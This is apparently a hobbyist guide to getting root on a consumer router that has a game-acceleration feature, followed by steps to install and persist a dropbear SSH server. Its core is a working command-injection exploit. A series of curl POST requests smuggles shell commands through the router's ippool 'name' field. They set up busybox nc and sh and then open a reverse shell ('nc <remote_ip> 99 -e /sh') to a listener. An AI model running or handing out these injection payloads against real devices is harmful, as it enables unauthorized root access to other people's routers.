# Obtaining a reverse shell

NOTE: The router needs to have the game acceleration feature. A reverse shell on routers without the game accelerator feature is still possible, though I haven't investigated it yet.

1. Start remote shell listener on your machine: `nc -lvnp 99`
2. Replace `<stok>` with the actual session token from `192.168.1.1`, `<ip>` with your IP address.
3. Send:
```bash
curl -X POST -d '{"ippool":{"table":"ippool","para":{"name":";ln -sf opt/*/*/*/busybox nc&","start_ip":"2.2.2.2","end_ip":"2.2.2.2","ref":"0"},"name":"ippool_1"},"method":"add"}' http://192.168.1.1/stok=<stok>/ds
curl -X POST -d '{"ippool":{"name":["ippool_1"]},"method":"delete"}' http://192.168.1.1/stok=<stok>/ds
curl -X POST -d '{"ippool":{"table":"ippool","para":{"name":";ln -sf opt/*/*/*/busybox sh&","start_ip":"2.2.2.2","end_ip":"2.2.2.2","ref":"0"},"name":"ippool_1"},"method":"add"}' http://192.168.1.1/stok=<stok>/ds
curl -X POST -d '{"ippool":{"name":["ippool_1"]},"method":"delete"}' http://192.168.1.1/stok=<stok>/ds
curl -X POST -d '{"ippool":{"table":"ippool","para":{"name":";/nc <remote_ip> 99 -e /sh&","start_ip":"2.2.2.2","end_ip":"2.2.2.2","ref":"0"},"name":"ippool_1"},"method":"add"}' http://192.168.1.1/stok=<stok>/ds
curl -X POST -d '{"ippool":{"name":["ippool_1"]},"method":"delete"}' http://192.168.1.1/stok=<stok>/ds
```
4. You should get a reverse shell on your listener.

You can also install a SSH server (e.g. dropbear) on the router for more stable access. See below for instructions.

# Installing a SSH server (dropbear)

```bash
# stderr to stdout
exec 2>&1

# install busybox applets
/opt/game_acc/rootfs/bin/busybox --install -s /bin

# setup login shell
passwd
sed -i '/\/sbin\/psh/s/^/#/' /etc/profile

# install dropbear (ssh)
opkg install http://archive.openwrt.org/releases/packages-17.01/arm_cortex-a9/base/dropbear_2017.75-5_arm_cortex-a9.ipk --add-arch all:1 --add-arch hsan:10 --add-arch arm_cortex-a9:20

# run dropbear
rm /etc/dropbear/dropbear_rsa_host_key
dropbear -E -R

# ssh (on host)
ssh -o HostKeyAlgorithms=+ssh-rsa -o PubkeyAcceptedAlgorithms=+ssh-rsa root@192.168.1.1
```

# Persistent ssh server

The `ssh` server won't start automatically after reboot.

Since the router does not use the `procd` init system on mainline OpenWRT (it uses `busybox init` instead), adding support for running `dropbear` on startup is a bit tricky. Down below I provided a procedure to achieve this, however I do NOT recommend it unless you are willing to tinker and you know what you are doing.

```bash
modify/copy opkg.conf to /etc/opkg.conf

opkg update
opkg install uci nano

wget -O /lib/functions.sh --no-check-certificate https://raw.githubusercontent.com/openwrt/openwrt/c4f14fab9b1009754df65e4142a09bfd54e95db1/package/base-files/files/lib/functions.sh

copy initd_dropbear to /etc/init.d/dropbear

chmod +x /etc/init.d/dropbear

/etc/init.d/dropbear enable
/etc/init.d/dropbear start
```